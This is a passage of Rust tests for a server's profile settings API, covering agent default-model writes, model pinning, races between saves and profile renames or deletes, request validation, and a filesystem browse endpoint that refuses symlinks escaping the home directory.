        let kept = json!({"mode": "plan", "effort": "low", "effort_by_model": {"x": "max"}});
        for (name, before, agent, key, after) in [
            (
                "no entry",
                json!({}),
                "claude",
                "claude",
                json!({"claude": {"model": "m"}}),
            ),
            (
                "entry with other fields",
                json!({"claude": kept}),
                "claude",
                "claude",
                json!({"claude": {"mode": "plan", "effort": "low", "effort_by_model": {"x": "max"}, "model": "m"}}),
            ),
            (
                "another Agent's entry",
                json!({"opencode": {"model": "o", "pin_model": true}}),
                "claude",
                "claude",
                json!({"opencode": {"model": "o", "pin_model": true}, "claude": {"model": "m"}}),
            ),
            (
                "legacy alias with only claude set",
                json!({"claude": {"model": "old"}}),
                "claude-code",
                "claude",
                json!({"claude": {"model": "m"}}),
            ),
            (
                "legacy alias with its own entry",
                json!({"claude": {"model": "c"}, "claude-code": {"model": "own"}}),
                "claude-code",
                "claude-code",
                json!({"claude": {"model": "c"}, "claude-code": {"model": "m"}}),
            ),
        ] {
            set_profile_acp_defaults("work", before);
            let (status, _, body) = put_default_model(&state, "work", agent, " m ").await;
            assert_eq!(status, StatusCode::OK, "{name}: {body}");
            assert_eq!(
                body,
                json!({"profile": "work", "agent_key": key, "model": "m", "pinned": false}),
                "{name}"
            );
            assert_eq!(
                profile_acp("work"),
                json!({"acp_defaults": after}),
                "{name}"
            );
            assert_eq!(get_default_model("work", agent).await, body, "{name}");
        }
        set_profile_acp_defaults("work", json!({}));
        put_default_model(&state, "work", "claude", "m").await;
        let resolved = crate::session::resolve_config("work").unwrap();
        assert_eq!(
            resolved
                .acp
                .acp_defaults_for("claude")
                .unwrap()
                .effort
                .as_deref(),
            Some("high"),
            "a machine-level effort stays inherited"
        );
    }

    /// A pin the profile resolves, from either layer, refuses the write and leaves the profile
    /// file untouched, including a pin saved after the caller last read the default and a
    /// pin with no model yet, which the write would make a pin.
    #[tokio::test]
    #[serial_test::serial]
    async fn agent_default_model_put_refuses_a_pin_in_either_layer() {
        use serde_json::json;
        let _home = crate::session::test_support::isolate_app_dir();
        crate::session::create_profile("work").unwrap();
        let state = crate::server::test_support::build_test_app_state(Vec::new());
        let pin = |model: &str| json!({"claude": {"model": model, "pin_model": true}});
        for (name, profile, machine, requested) in [
            ("pinned in the profile", pin("p"), json!({}), "m"),
            ("pinned on the machine", json!({}), pin("p"), "m"),
            ("pinned to the requested model", pin("m"), json!({}), "m"),
            (
                "a pin with no model in the profile",
                json!({"claude": {"pin_model": true}}),
                json!({}),
                "m",
            ),
            (
                "a pin with no model on the machine",
                json!({}),
                json!({"claude": {"pin_model": true}}),
                "m",
            ),
        ] {
            set_machine_acp_defaults(json!({}));
            set_profile_acp_defaults("work", json!({}));
            assert_eq!(
                get_default_model("work", "claude").await["pinned"],
                false,
                "{name}"
            );
            set_machine_acp_defaults(machine);
            set_profile_acp_defaults("work", profile);
            assert_eq!(
                get_default_model("work", "claude").await["pinned"],
                true,
                "{name}"
            );
            let path =
                crate::session::config::profile_config::get_profile_config_path("work").unwrap();
            let file = std::fs::read(&path).unwrap_or_default();
            let (status, code, body) = put_default_model(&state, "work", "claude", requested).await;
            assert_eq!(status, StatusCode::CONFLICT, "{name}: {body}");
            assert_eq!(code.as_deref(), Some("model_pinned"), "{name}");
            assert_eq!(body["error"], "model_pinned", "{name}");
            assert_eq!(std::fs::read(&path).unwrap_or_default(), file, "{name}");
        }
        // The profile's `pin_model` overrides the machine's, as a spawn resolves it.
        set_machine_acp_defaults(pin("p"));
        set_profile_acp_defaults("work", json!({"claude": {"pin_model": false}}));
        assert_eq!(get_default_model("work", "claude").await["pinned"], false);
        let (status, _, body) = put_default_model(&state, "work", "claude", "m").await;
        assert_eq!(
            status,
            StatusCode::OK,
            "machine pins, profile unpins: {body}"
        );
    }

    /// What an op paused at a checkpoint answered, for the failure when it answers first.
    trait CheckpointAnswer {
        async fn describe(self) -> String;
    }

    impl CheckpointAnswer for axum::response::Response {
        async fn describe(self) -> String {
            let status = self.status();
            let body = axum::body::to_bytes(self.into_body(), usize::MAX)
                .await
                .unwrap_or_default();
            format!("{status}: {}", String::from_utf8_lossy(&body))
        }
    }

    impl CheckpointAnswer for (StatusCode, Option<String>, serde_json::Value) {
        async fn describe(self) -> String {
            let (status, code, body) = self;
            format!("{status} ({code:?}): {body}")
        }
    }

    /// Waits for `op` to signal `entered` from `slot`'s pause. If `op` answers first, or never
    /// gets there, it clears the slot and fails with what `op` answered instead of hanging.
    async fn reach_checkpoint<T: CheckpointAnswer>(
        slot: &std::sync::Mutex<Option<ProfileCommitPause>>,
        entered: tokio::sync::oneshot::Receiver<()>,
        op: &mut tokio::task::JoinHandle<T>,
        what: &str,
    ) {
        let answered = tokio::select! {
            reached = entered => {
                if reached.is_ok() {
                    return;
                }
                None
            }
            answer = &mut *op => Some(answer),
            () = tokio::time::sleep(std::time::Duration::from_secs(10)) => None,
        };
        slot.lock().unwrap().take();
        match answered {
            Some(Ok(answer)) => {
                panic!(
                    "{what} answered before its checkpoint: {}",
                    answer.describe().await
                );
            }
            Some(Err(e)) => panic!("{what} ended before its checkpoint: {e}"),
            None => panic!("{what} never reached its checkpoint"),
        }
    }

    /// A rename or delete reaching the profile between a settings save's check and its write
    /// waits for the write, even when the request is cancelled, so nothing recreates the old
    /// name. A cancelled save still records its stamp, so an older write of the leaf is stale.
    #[tokio::test(flavor = "multi_thread", worker_threads = 2)]
    #[serial_test::serial]
    async fn settings_saves_hold_the_namespace_from_their_check_to_their_write(
    ) -> anyhow::Result<()> {
        use crate::daemon::ProfileMutation;
        use serde_json::json;
        let mutation = |rename: bool| {
            if rename {
                ProfileMutation::Rename {
                    name: "work".into(),
                    body: crate::daemon::RenameProfileBody {
                        new_name: "renamed".into(),
                    },
                }
            } else {
                ProfileMutation::Delete {
                    name: "work".into(),
                    query: Default::default(),
                }
            }
        };
        // `PATCH /api/profiles/work/settings`, or `PATCH /api/settings` at work's profile layer.
        let save = |state: Arc<AppState>, via_settings: bool, stamp: String| async move {
            let mut headers = HeaderMap::new();
            headers.insert(WRITE_STAMP_HEADER, stamp.parse().unwrap());
            let body = Ok(Json(json!({"session": {"default_tool": "codex"}})));
            let loopback = Some(axum::Extension(Principal::LocalPeer { uid: 0 }));
            if via_settings {
                let query = SettingsQuery {
                    profile: Some("work".into()),
                    layer: Some("profile".into()),
                };
                update_settings(
                    State(state),
                    axum::extract::Query(query),
                    headers,
                    None,
                    loopback,
                    body,
                )
                .await
                .into_response()
            } else {
                update_profile_settings(
                    State(state),
                    axum::extract::Path("work".into()),
                    headers,
                    None,
                    loopback,
                    body,
                )
                .await
                .into_response()
            }
        };
        for (row, (name, via_settings, rename, cancelled)) in [
            ("profile settings, rename", false, true, false),
            ("profile settings, delete", false, false, false),
            ("profile settings, rename, cancelled", false, true, true),
            ("profile settings, delete, cancelled", false, false, true),
            ("settings, rename, cancelled", true, true, true),
        ]
        .into_iter()
        .enumerate()
        {
            // A fresh app dir per row, so no row sees another's profiles. The stamp table is
            // process-wide, so each row stamps from its own tab.
            let _home = crate::session::test_support::isolate_app_dir();
            let root = crate::session::get_app_dir()?;
            crate::session::purge_owners::initialize(&root)?;
            let state = crate::server::test_support::build_test_app_state(Vec::new());
            let tab = format!("namespace-race-{row}");
            // A delete must leave a profile behind.
            crate::session::create_profile("other")?;
            crate::session::create_profile("work")?;
            crate::server::test_support::refresh_canonical_metadata_for_test(&state).await;
            let (entered, checked) = tokio::sync::oneshot::channel();
            let (resume, paused) = std::sync::mpsc::channel();
            *PROFILE_PATCH_CHECKED.lock().unwrap() = Some(ProfileCommitPause {
                profile: "work".into(),
                entered,
                resume: paused,
            });
            let mut patch = tokio::spawn(save(state.clone(), via_settings, format!("{tab}.5")));
            reach_checkpoint(&PROFILE_PATCH_CHECKED, checked, &mut patch, name).await;
            assert!(
                state.profile_namespace.try_write().is_err(),
                "{name}: the save must hold the namespace between its check and its write"
            );
            let patch = if cancelled {
                patch.abort();
                assert!(patch.await.unwrap_err().is_cancelled(), "{name}");
                assert!(
                    state.profile_namespace.try_write().is_err(),
                    "{name}: the cancelled save's write must keep the namespace"
                );
                None
            } else {
                Some(patch)
            };
            let commit = tokio::spawn(commit_profile(state.clone(), mutation(rename)));
            // With the namespace held, a failed read means the mutation is queued for it.
            let deadline = tokio::time::Instant::now() + std::time::Duration::from_secs(10);
            while state.profile_namespace.try_read().is_ok() {
                assert!(
                    tokio::time::Instant::now() < deadline,
                    "{name} never queued"
                );
                tokio::task::yield_now().await;
            }
            assert!(!commit.is_finished(), "{name}");
            resume.send(())?;
            if let Some(patch) = patch {
                assert_eq!(patch.await?.status(), StatusCode::OK, "{name}");
            }
            // The mutation gets the namespace only once the write releases it.
            assert_eq!(commit.await?.status(), StatusCode::OK, "{name}");
            assert!(
                !root.join("profiles/work").exists(),
                "{name}: the save recreated the profile"
            );
            if rename {
                let config = crate::session::load_profile_config("renamed")?;
                assert_eq!(
                    config.overrides["session"]["default_tool"], "codex",
                    "{name}: the rename dropped the saved leaf"
                );
            }
            // Recorded by the write itself: an older stamp of the leaf is stale, where an
            // unrecorded one would reach the missing profile and fail.
            let older = save(state.clone(), via_settings, format!("{tab}.4")).await;
            assert_eq!(
                older.status(),
                StatusCode::CONFLICT,
                "{name}: the save's stamp wasn't recorded"
            );
        }
        Ok(())
    }

    /// An unqualified settings save that arrives while a rename of the served profile holds the
    /// namespace waits before reading the served name, so it saves to the renamed profile.
    #[tokio::test(flavor = "multi_thread", worker_threads = 2)]
    #[serial_test::serial]
    async fn an_unqualified_save_during_a_rename_saves_to_the_renamed_profile() -> anyhow::Result<()>
    {
        use serde_json::json;
        let _home = crate::session::test_support::isolate_app_dir();
        let root = crate::session::get_app_dir()?;
        crate::session::purge_owners::initialize(&root)?;
        let state = crate::server::test_support::build_test_app_state(Vec::new());
        crate::session::create_profile("work")?;
        let served = state.served_profile().to_string();
        state.rename_served_profile(&served, "work");
        crate::server::test_support::refresh_canonical_metadata_for_test(&state).await;
        let (entered, committed) = tokio::sync::oneshot::channel();
        let (resume, paused) = std::sync::mpsc::channel();
        *PROFILE_COMMIT_PAUSE.lock().unwrap() = Some(ProfileCommitPause {
            profile: "work".into(),
            entered,
            resume: paused,
        });
        let mut rename = tokio::spawn(commit_profile(
            state.clone(),
            crate::daemon::ProfileMutation::Rename {
                name: "work".into(),
                body: crate::daemon::RenameProfileBody {
                    new_name: "renamed".into(),
                },
            },
        ));
        // Paused under the namespace, with the directory moved and the served name not yet.
        reach_checkpoint(&PROFILE_COMMIT_PAUSE, committed, &mut rename, "the rename").await;
        assert_eq!(&*state.served_profile(), "work");
        let save = update_settings(
            State(state.clone()),
            axum::extract::Query(SettingsQuery {
                profile: None,
                layer: None,
            }),
            HeaderMap::new(),
            None,
            Some(axum::Extension(Principal::LocalPeer { uid: 0 })),
            Ok(Json(json!({"session": {"default_tool": "codex"}}))),
        );
        tokio::pin!(save);
        assert!(futures_util::poll!(&mut save).is_pending());
        resume.send(())?;
        assert_eq!(rename.await?.status(), StatusCode::OK);
        assert_eq!(
            save.await.status(),
            StatusCode::OK,
            "the save addressed the profile's old name"
        );
        assert_eq!(
            crate::session::load_profile_config("renamed")?.overrides["session"]["default_tool"],
            "codex"
        );
        Ok(())
    }

    #[tokio::test]
    #[serial_test::serial]
    async fn agent_default_model_put_rejects_requests_it_cannot_apply() {
        let _home = crate::session::test_support::isolate_app_dir();
        crate::session::create_profile("work").unwrap();
        crate::session::update_profile_config("work", |p| {
            p.overrides.insert(
                "session".to_string(),
                serde_json::json!({
                    "agent_acp_cmd": {"mine": "my-agent --acp", "broken": "my-agent 'unclosed"},
                    "agent_detect_as": {"corp-claude": "claude"},
                }),
            );
            Ok(())
        })
        .unwrap();
        let state = crate::server::test_support::build_test_app_state(Vec::new());
        let read_only =
            crate::server::test_support::build_test_app_state_configured(Vec::new(), |state| {
                state.read_only = true
            });
        let cityhall = crate::server::test_support::build_test_app_state_cityhall(Vec::new());
        for (name, state, profile, agent, model, status, code) in [
            (
                "read-only",
                &read_only,
                "work",
                "claude",
                "m",
                StatusCode::FORBIDDEN,
                "read_only",
            ),
            (
                "CityHall",
                &cityhall,
                "work",
                "claude",
                "m",
                StatusCode::FORBIDDEN,
                "cityhall_mode",
            ),
            (
                "unknown profile",
                &state,
                "nope",
                "claude",
                "m",
                StatusCode::NOT_FOUND,
                "not_found",
            ),
            (
                "empty model",
                &state,
                "work",
                "claude",
                "  ",
                StatusCode::BAD_REQUEST,
                "validation_failed",
            ),
            (
                "unknown Agent",
                &state,
                "work",
                "no-such-agent",
                "m",
                StatusCode::BAD_REQUEST,
                "unknown_agent",
            ),
            // The spawn reads a detect-as Agent's defaults under its base, never this name.
            (
                "detect-as only",
                &state,
                "work",
                "corp-claude",
                "m",
                StatusCode::BAD_REQUEST,
                "unknown_agent",
            ),
            (
                "invalid command",
                &state,
                "work",
                "broken",
                "m",
                StatusCode::BAD_REQUEST,
                "unknown_agent",
            ),
            (
                "custom Agent",
                &state,
                "work",
                "mine",
                "m",
                StatusCode::OK,
                "",
            ),
        ] {
            let before = profile_acp("work");
            let (got, _, body) = put_default_model(state, profile, agent, model).await;
            assert_eq!(got, status, "{name}: {body}");
            if status == StatusCode::OK {
                assert_eq!(profile_acp("work")["acp_defaults"]["mine"]["model"], "m");
            } else {
                assert_eq!(body["error"], code, "{name}");
                assert_eq!(profile_acp("work"), before, "{name}");
            }
            if name == "detect-as only" {
                assert_eq!(
                    body["message"],
                    "corp-claude runs as Claude Code in Structured view, so it uses Claude Code's Agent defaults."
                );
            }
        }

        // A first run with no profiles has none to write to, and mints none.
        let profiles = crate::session::get_app_dir().unwrap().join("profiles");
        std::fs::remove_dir_all(&profiles).unwrap();
        let (got, _, body) = put_default_model(&state, "fresh", "claude", "m").await;
        assert_eq!(got, StatusCode::NOT_FOUND, "{body}");
        assert_eq!(body["error"], "not_found");
        assert!(!profiles.join("fresh").exists());
    }

    #[cfg(unix)]
    async fn browse(
        state: &Arc<AppState>,
        path: &std::path::Path,
        limit: Option<usize>,
        show_hidden: bool,
    ) -> (StatusCode, serde_json::Value) {
        let query = BrowseQuery {
            path: path.to_string_lossy().into_owned(),
            limit,
            filter: None,
            show_hidden,
        };
        let response = browse_filesystem(State(state.clone()), axum::extract::Query(query))
            .await
            .into_response();
        let status = response.status();
        let body = to_bytes(response.into_body(), 1 << 20).await.unwrap();
        (status, serde_json::from_slice(&body).unwrap())
    }

    #[cfg(unix)]
    #[tokio::test]
    #[serial_test::serial]
    async fn browse_filesystem_refuses_paths_that_resolve_outside_home() {
        let tmp = tempfile::TempDir::new().unwrap();
        let root = tmp.path().canonicalize().unwrap();
        let (home, outside) = (root.join("home"), root.join("outside"));
        std::fs::create_dir(&home).unwrap();
        std::fs::create_dir(&outside).unwrap();
        std::os::unix::fs::symlink(&outside, home.join("escape")).unwrap();
        let _home = crate::session::test_support::isolate_home(&home);
        let state = crate::server::test_support::build_test_app_state(Vec::new());
        for path in [outside, home.join("escape")] {
            let (status, body) = browse(&state, &path, None, false).await;
            assert_eq!(status, StatusCode::BAD_REQUEST, "{}", path.display());
            assert_eq!(body["message"], "Path is outside the home directory");
        }
        let (status, _) = browse(&state, &home, None, false).await;
        assert_eq!(status, StatusCode::OK);
    }
}
